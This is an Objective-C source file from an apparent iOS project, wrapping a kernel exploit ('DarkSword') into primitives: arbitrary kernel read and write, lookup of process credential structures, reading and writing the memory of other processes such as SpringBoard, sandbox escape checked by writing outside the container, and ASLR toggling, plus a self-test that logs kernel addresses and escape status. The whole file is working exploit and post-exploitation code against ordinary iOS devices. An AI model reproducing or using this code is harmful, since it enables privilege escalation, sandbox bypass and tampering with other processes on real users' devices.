//
//  KernelPrimitives.m
//  VantaHUD
//

#import "KernelPrimitives.h"

#import "darksword_api_shim.h"
#import "darksword.h"
#import "offsets.h"
#import "utils.h"
#import "vm.h"
#import "sbx.h"

#import <UIKit/UIKit.h>
#import <mach/mach.h>
// NOTE: <mach/mach_vm.h> is a stub on the iOS SDK (emits "#error mach_vm.h unsupported")
// and <mach/mach.h> does not export the mach_vm_* prototypes either, so declare the one
// we use locally - same approach as TaskRop/vm.m and TaskRop/RemoteCall.m.
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t address, mach_vm_size_t size);
#import <syslog.h>
#import <sys/mman.h>
#import <errno.h>
#import <stdlib.h>
#import <stdarg.h>
#import <string.h>

NSErrorDomain const KPErrorDomain = @"KPErrorDomain";

static NSString *KPLine(NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    return s;
}

static NSError *KPError(KPErrorCode code, NSString *message) {
    return [NSError errorWithDomain:KPErrorDomain
                               code:code
                           userInfo:@{NSLocalizedDescriptionKey: message ?: @""}];
}

static void KPSbxLog(const char *message) {
    if (message != NULL) {
        syslog(LOG_NOTICE, "[KPSBX] %s", message);
    }
}

// 注意：block 不支持可变参数（Clang 限制），自检日志统一走这个 C 函数。
static void KPAppend(NSMutableArray<NSString *> *log, NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    [log addObject:line];
    syslog(LOG_NOTICE, "[KP] %s", line.UTF8String ?: "");
}

@interface KernelPrimitives ()
@property (nonatomic, assign) BOOL booted;
@property (nonatomic, assign) BOOL sandboxEscaped;
@property (nonatomic, assign) BOOL kernelBaseVerified;
@property (nonatomic, assign) BOOL aslrEnabled;
@property (nonatomic, assign) uint64_t cachedProc;
@property (nonatomic, assign) uint64_t cachedUcred;
@property (nonatomic, assign) uint64_t cachedLabel;
@property (nonatomic, strong) NSMutableDictionary<NSNumber *, NSArray<NSNumber *> *> *remoteMaps;
@property (nonatomic, strong) NSLock *mapLock;
- (void)refreshStateAfterBoot;
- (void)flushLog:(NSArray<NSString *> *)lines toPath:(NSString *)path;
@end

@implementation KernelPrimitives

+ (instancetype)shared {
    static dispatch_once_t once;
    static KernelPrimitives *inst = nil;
    dispatch_once(&once, ^{
        inst = [[KernelPrimitives alloc] init];
    });
    return inst;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _remoteMaps = [NSMutableDictionary dictionary];
        _mapLock = [[NSLock alloc] init];
    }
    return self;
}

#pragma mark - 启动

- (void)bootWithCompletion:(void (^)(BOOL, NSError *))completion {
    void (^finish)(BOOL, NSError *) = ^(BOOL ok, NSError *err) {
        if (completion) {
            dispatch_async(dispatch_get_main_queue(), ^{ completion(ok, err); });
        }
    };

    if (self.booted && ds_is_ready()) {
        finish(YES, nil);
        return;
    }

    DarkSwordAPIShim *shim = [DarkSwordAPIShim sharedShim];
    [shim bindLaraBackend];
    [shim initExploitWithCompletion:^(BOOL success, NSError *error) {
        if (!success) {
            syslog(LOG_NOTICE, "[KP] boot failed: %s", error.localizedDescription.UTF8String ?: "?");
            finish(NO, error ?: KPError(KPErrorExploitFailed, @"ds_run 失败"));
            return;
        }
        [self refreshStateAfterBoot];
        if (!self.booted) {
            finish(NO, KPError(KPErrorExploitFailed, @"ds_is_ready() 为 false"));
            return;
        }
        if (!self.kernelBaseVerified) {
            syslog(LOG_NOTICE, "[KP] kernel_base magic mismatch @0x%llx", [self state].kernelBase);
        }
        finish(YES, nil);
    }];
}

- (BOOL)bootWithError:(NSError **)error {
    if (self.booted && ds_is_ready()) {
        return YES;
    }
    if ([NSThread isMainThread]) {
        if (error) {
            *error = KPError(KPErrorNotBooted, @"bootWithError 会同步等待 ds_run，禁止在主线程调用；请用 bootWithCompletion");
        }
        return NO;
    }

    __block BOOL ok = NO;
    __block NSError *bootError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [self bootWithCompletion:^(BOOL success, NSError *_Nullable err) {
        ok = success;
        bootError = err;
        dispatch_semaphore_signal(sem);
    }];
    // completion 回主线程；此处为后台线程，主线程可正常派发。
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(180 * NSEC_PER_SEC)));
    if (!ok && error) {
        *error = bootError ?: KPError(KPErrorExploitFailed, @"boot 超时（180s）");
    }
    return ok;
}

- (void)refreshStateAfterBoot {
    self.booted = ds_is_ready();
    if (!self.booted) {
        return;
    }
    uint64_t base = ds_get_kernel_base();
    uint32_t magic = base ? ds_kread32(base) : 0;
    self.kernelBaseVerified = (magic == 0xFEEDFACF || magic == 0xFEEDFACE);

    uint64_t proc = ds_get_our_proc();
    if (!proc) {
        proc = ourproc();
    }
    uint64_t ucred = 0, label = 0;
    if (proc && off_proc_p_proc_ro && off_proc_ro_p_ucred) {
        uint64_t procRo = ds_kreadptr(proc + off_proc_p_proc_ro);
        if (procRo) {
            ucred = ds_kreadptr(procRo + off_proc_ro_p_ucred);
        }
        if (!ucred) {
            // 旧布局回退：proc 直挂 ucred
            ucred = ds_kreadptr(proc + 0x10);
        }
        if (ucred && off_ucred_cr_label) {
            label = ds_kreadptr(ucred + off_ucred_cr_label);
        }
    }
    self.cachedProc = proc;
    self.cachedUcred = ucred;
    self.cachedLabel = label;
}

- (KPState)state {
    KPState s = {0};
    s.ready = self.booted && ds_is_ready();
    s.kernelBaseVerified = self.kernelBaseVerified;
    s.sandboxEscaped = self.sandboxEscaped;
    s.aslrEnabled = self.aslrEnabled;
    if (s.ready) {
        s.kernelBase = ds_get_kernel_base();
        s.kernelSlide = ds_get_kernel_slide();
        s.t1szBoot = t1sz_boot;
        s.ourProc = self.cachedProc;
        s.ourTask = ds_get_our_task();
        s.ourUcred = self.cachedUcred;
        s.ourLabel = self.cachedLabel;
    }
    return s;
}

#pragma mark - 内核读写

- (BOOL)readKernel:(uint64_t)address into:(void *)buffer size:(size_t)size {
    if (!ds_is_ready() || buffer == NULL || size == 0) {
        return NO;
    }
    ds_kread(address, buffer, (uint64_t)size);
    return YES;
}

- (BOOL)writeKernel:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    if (!ds_is_ready() || buffer == NULL || size == 0) {
        return NO;
    }
    ds_kwrite(address, (void *)buffer, (uint64_t)size);
    return YES;
}

- (uint64_t)readKernel64:(uint64_t)address {
    return ds_is_ready() ? ds_kread64(address) : 0;
}

- (uint32_t)readKernel32:(uint64_t)address {
    return ds_is_ready() ? ds_kread32(address) : 0;
}

#pragma mark - 进程 / 任务

- (uint64_t)procForPID:(int)pid {
    if (!ds_is_ready() || pid <= 0) {
        return 0;
    }
    return procbypid((pid_t)pid);
}

- (uint64_t)procNamed:(const char *)name {
    if (!ds_is_ready() || name == NULL) {
        return 0;
    }
    return procbyname(name);
}

- (uint64_t)taskForPID:(int)pid {
    uint64_t proc = [self procForPID:pid];
    return proc ? taskbyproc(proc) : 0;
}

- (uint64_t)vmMapForPID:(int)pid {
    uint64_t task = [self taskForPID:pid];
    return task ? task_get_vm_map(task) : 0;
}

- (NSArray<NSString *> *)processSnapshot {
    if (!ds_is_ready()) {
        return @[];
    }
    int count = 0;
    proc_entry_t *list = proclist(NULL, &count);
    if (list == NULL || count <= 0) {
        if (list) free_proclist(list);
        return @[];
    }
    NSMutableArray<NSString *> *rows = [NSMutableArray arrayWithCapacity:(NSUInteger)count];
    for (int i = 0; i < count; i++) {
        [rows addObject:KPLine(@"%d %s", list[i].pid, list[i].name)];
    }
    free_proclist(list);
    return rows;
}

#pragma mark - 任意进程内存

- (uint64_t)mapRemotePageForPID:(int)pid
                        address:(uint64_t)address
                           size:(uint64_t *)outSize
                          error:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return 0;
    }
    uint64_t vmMap = [self vmMapForPID:pid];
    if (!vmMap) {
        if (error) *error = KPError(KPErrorProcNotFound, KPLine(@"pid %d 的 vm_map 解析失败", pid));
        return 0;
    }

    uint64_t pageAddr = address & ~0xFFFULL;
    struct vmshmem shm = vmmapremotepage(vmMap, pageAddr);
    if (shm.localAddress == 0 || shm.port == 0) {
        if (error) *error = KPError(KPErrorRemoteMapFailed,
                                    KPLine(@"vmmapremotepage 失败 pid=%d addr=0x%llx", pid, pageAddr));
        return 0;
    }

    uint64_t pageSize = 0x4000; // 16K page（A17）
    [self.mapLock lock];
    self.remoteMaps[@(shm.localAddress)] = @[@(shm.port), @(pageSize), @(pageAddr)];
    [self.mapLock unlock];

    if (outSize) *outSize = pageSize;
    return shm.localAddress;
}

- (void)unmapRemotePage:(uint64_t)localAddress {
    [self.mapLock lock];
    NSArray<NSNumber *> *rec = self.remoteMaps[@(localAddress)];
    [self.remoteMaps removeObjectForKey:@(localAddress)];
    [self.mapLock unlock];

    if (rec.count < 2) {
        return;
    }
    uint64_t port = rec[0].unsignedLongLongValue;
    uint64_t size = rec[1].unsignedLongLongValue;
    mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)localAddress, (mach_vm_size_t)size);
    if (port) {
        mach_port_deallocate(mach_task_self_, (mach_port_t)port);
    }
}

- (BOOL)readRemote:(int)pid address:(uint64_t)address into:(void *)buffer size:(size_t)size {
    if (buffer == NULL || size == 0) {
        return NO;
    }
    uint8_t *dst = (uint8_t *)buffer;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = address + done;
        uint64_t off = cur & 0xFFF;
        size_t chunk = (size_t)(0x1000 - off);
        if (chunk > size - done) chunk = size - done;

        uint64_t local = [self mapRemotePageForPID:pid address:cur size:NULL error:NULL];
        if (!local) {
            return NO;
        }
        memcpy(dst + done, (const void *)(local + off), chunk);
        [self unmapRemotePage:local];
        done += chunk;
    }
    return YES;
}

- (BOOL)writeRemote:(int)pid address:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    if (buffer == NULL || size == 0) {
        return NO;
    }
    const uint8_t *src = (const uint8_t *)buffer;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = address + done;
        uint64_t off = cur & 0xFFF;
        size_t chunk = (size_t)(0x1000 - off);
        if (chunk > size - done) chunk = size - done;

        uint64_t local = [self mapRemotePageForPID:pid address:cur size:NULL error:NULL];
        if (!local) {
            return NO;
        }
        memcpy((void *)(local + off), src + done, chunk);
        [self unmapRemotePage:local];
        done += chunk;
    }
    return YES;
}

#pragma mark - 沙盒 / KASLR

- (BOOL)escapeSandboxWithError:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return NO;
    }
    sbx_setlogcallback(KPSbxLog);
    uint64_t selfProc = ds_get_our_proc();
    if (!selfProc) {
        selfProc = ourproc();
    }
    int rc = sbx_escape(selfProc);

    // 独立验证：写 /var/mobile 根目录（沙盒内默认拒绝）。
    NSString *probe = @"/var/mobile/.kp_sbx_probe";
    BOOL wrote = [[NSDate date].description writeToFile:probe
                                            atomically:YES
                                              encoding:NSUTF8StringEncoding
                                                 error:NULL];
    if (wrote) {
        [[NSFileManager defaultManager] removeItemAtPath:probe error:NULL];
    }
    self.sandboxEscaped = (rc == 0) && wrote;

    if (!self.sandboxEscaped) {
        if (error) {
            *error = KPError(KPErrorSandboxEscape,
                             KPLine(@"sbx_escape rc=%d, /var/mobile 写验证=%@", rc, wrote ? @"OK" : @"FAIL"));
        }
        return NO;
    }
    return YES;
}

- (BOOL)refreshASLRState {
    if (!ds_is_ready()) {
        return NO;
    }
    getaslrstate();
    self.aslrEnabled = aslrstate;
    return self.aslrEnabled;
}

- (BOOL)toggleASLR {
    if (!ds_is_ready()) {
        return NO;
    }
    toggleaslr();
    return [self refreshASLRState];
}

#pragma mark - 自检

- (void)runSelfTestToPath:(NSString *)path
               completion:(void (^)(BOOL, NSString *))completion {
    NSMutableArray<NSString *> *log = [NSMutableArray array];

    BOOL skipSandbox = NO;
    const char *sbxEnv = getenv("AXSBX");
    if (sbxEnv && strcmp(sbxEnv, "0") == 0) {
        skipSandbox = YES;
    }

    KPAppend(log, @"device=%@ os=%@", [[UIDevice currentDevice] model], [[UIDevice currentDevice] systemVersion]);
    KPAppend(log, @"stage=0 pid=%d", getpid());

    [self bootWithCompletion:^(BOOL success, NSError *_Nullable bootError) {
        if (!success) {
            KPAppend(log, @"boot=FAIL err=%@", bootError.localizedDescription ?: @"?");
            [self flushLog:log toPath:path];
            if (completion) dispatch_async(dispatch_get_main_queue(), ^{ completion(NO, @"boot 失败"); });
            return;
        }

        KPState st = [self state];
        KPAppend(log, @"stage=1 boot=OK ready=%d", st.ready);
        KPAppend(log, @"kernel_base=0x%llx slide=0x%llx t1sz_boot=0x%llx magic=%d",
                 st.kernelBase, st.kernelSlide, st.t1szBoot, st.kernelBaseVerified);
        KPAppend(log, @"our_proc=0x%llx our_task=0x%llx ucred=0x%llx label=0x%llx",
                 st.ourProc, st.ourTask, st.ourUcred, st.ourLabel);

        // 内核读回证：kernel_base 起 16 字节
        uint8_t hdr[16] = {0};
        [self readKernel:st.kernelBase into:hdr size:sizeof(hdr)];
        NSMutableString *hex = [NSMutableString string];
        for (size_t i = 0; i < sizeof(hdr); i++) {
            [hex appendFormat:@"%02x", hdr[i]];
        }
        KPAppend(log, @"kernel_head=%s", hex.UTF8String);

        // 进程枚举
        NSArray<NSString *> *procs = [self processSnapshot];
        KPAppend(log, @"proc_count=%lu", (unsigned long)procs.count);
        for (NSUInteger i = 0; i < procs.count && i < 8; i++) {
            KPAppend(log, @"proc[%lu]=%@", (unsigned long)i, procs[i]);
        }

        // 跨进程读 SpringBoard（mach_vm 直写原语的读侧验证）
        int sbPid = -1;
        for (NSString *row in procs) {
            if ([row hasSuffix:@" SpringBoard"]) {
                sbPid = row.intValue;
                break;
            }
        }
        if (sbPid > 0) {
            uint64_t sbProc = [self procForPID:sbPid];
            uint64_t sbTask = [self taskForPID:sbPid];
            uint64_t sbVmMap = [self vmMapForPID:sbPid];
            KPAppend(log, @"springboard pid=%d proc=0x%llx task=0x%llx vmmap=0x%llx",
                     sbPid, sbProc, sbTask, sbVmMap);

            uint64_t mappedSize = 0;
            NSError *mapErr = nil;
            // NOTE: sbProc is a KERNEL heap address, not a user mapping inside SpringBoard's
            // vm_map - vmmapremotepage() only resolves USER pages of the target map, so feeding
            // it sbProc is meaningless. The real end-to-end check uses our own known user page.
            uint64_t local = [self mapRemotePageForPID:sbPid address:sbProc size:&mappedSize error:&mapErr];
            KPAppend(log, @"sb_kaddr_map=%@ (expected FAIL: kernel addr not in user vm_map)",
                     local ? @"unexpected-OK" : @"FAIL");
            if (local) {
                [self unmapRemotePage:local];
            }
        } else {
            KPAppend(log, @"springboard=NOT_FOUND");
        }

        // 端到端跨进程映射验证：本进程 mmap 一页并写入特征值，
        // 再经 vmmapremotepage 反射回来逐字节比对
        {
            size_t pg = 0x4000;
            void *buf = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                             MAP_PRIVATE | MAP_ANON, -1, 0);
            if (buf == MAP_FAILED) {
                KPAppend(log, @"selfmap=MMAP_FAIL errno=%d", errno);
            } else {
                const char *sig = "AXQ-PROBE-0xDEADBEEF";
                memset(buf, 0, pg);
                memcpy(buf, sig, strlen(sig) + 1);
                uint64_t outSz = 0;
                NSError *err = nil;
                uint64_t mlocal = [self mapRemotePageForPID:getpid()
                                                    address:(uint64_t)(uintptr_t)buf
                                                       size:&outSz
                                                      error:&err];
                if (mlocal) {
                    int cmp = memcmp((const void *)(uintptr_t)mlocal, buf, strlen(sig) + 1);
                    KPAppend(log, @"selfmap=OK local=0x%llx size=0x%llx match=%d sig=%.22s",
                             mlocal, outSz, cmp == 0, (const char *)(uintptr_t)mlocal);
                    [self unmapRemotePage:mlocal];
                } else {
                    KPAppend(log, @"selfmap=FAIL %@", err.localizedDescription ?: @"?");
                }
                munmap(buf, pg);
            }
        }

        // KASLR
        BOOL aslr = [self refreshASLRState];
        KPAppend(log, @"aslr_enabled=%d (P_DISABLE_ASLR=%d)", aslr, !aslr);

        // 沙盒
        if (skipSandbox) {
            KPAppend(log, @"sandbox=SKIPPED (AXSBX=0)");
        } else {
            NSError *sbxErr = nil;
            BOOL sbxOk = [self escapeSandboxWithError:&sbxErr];
            KPAppend(log, @"sandbox=%@ %@", sbxOk ? @"ESCAPED" : @"FAIL", sbxErr.localizedDescription ?: @"");
        }

        BOOL allOk = st.ready && st.kernelBaseVerified && sbPid > 0;
        KPAppend(log, @"result=%@", allOk ? @"PASS" : @"PARTIAL");
        [self flushLog:log toPath:path];

        NSString *summary = KPLine(@"base=0x%llx slide=0x%llx verified=%d sbx=%d procs=%lu",
                                   st.kernelBase, st.kernelSlide, st.kernelBaseVerified,
                                   self.sandboxEscaped, (unsigned long)procs.count);
        if (completion) dispatch_async(dispatch_get_main_queue(), ^{ completion(allOk, summary); });
    }];
}

- (void)flushLog:(NSArray<NSString *> *)lines toPath:(NSString *)path {
    NSMutableString *out = [NSMutableString string];
    for (NSString *l in lines) {
        [out appendFormat:@"[KP] %@\n", l];
    }
    NSError *writeError = nil;
    [out writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&writeError];
    if (writeError) {
        syslog(LOG_NOTICE, "[KP] log write failed: %s", writeError.localizedDescription.UTF8String ?: "?");
    }
}

@end
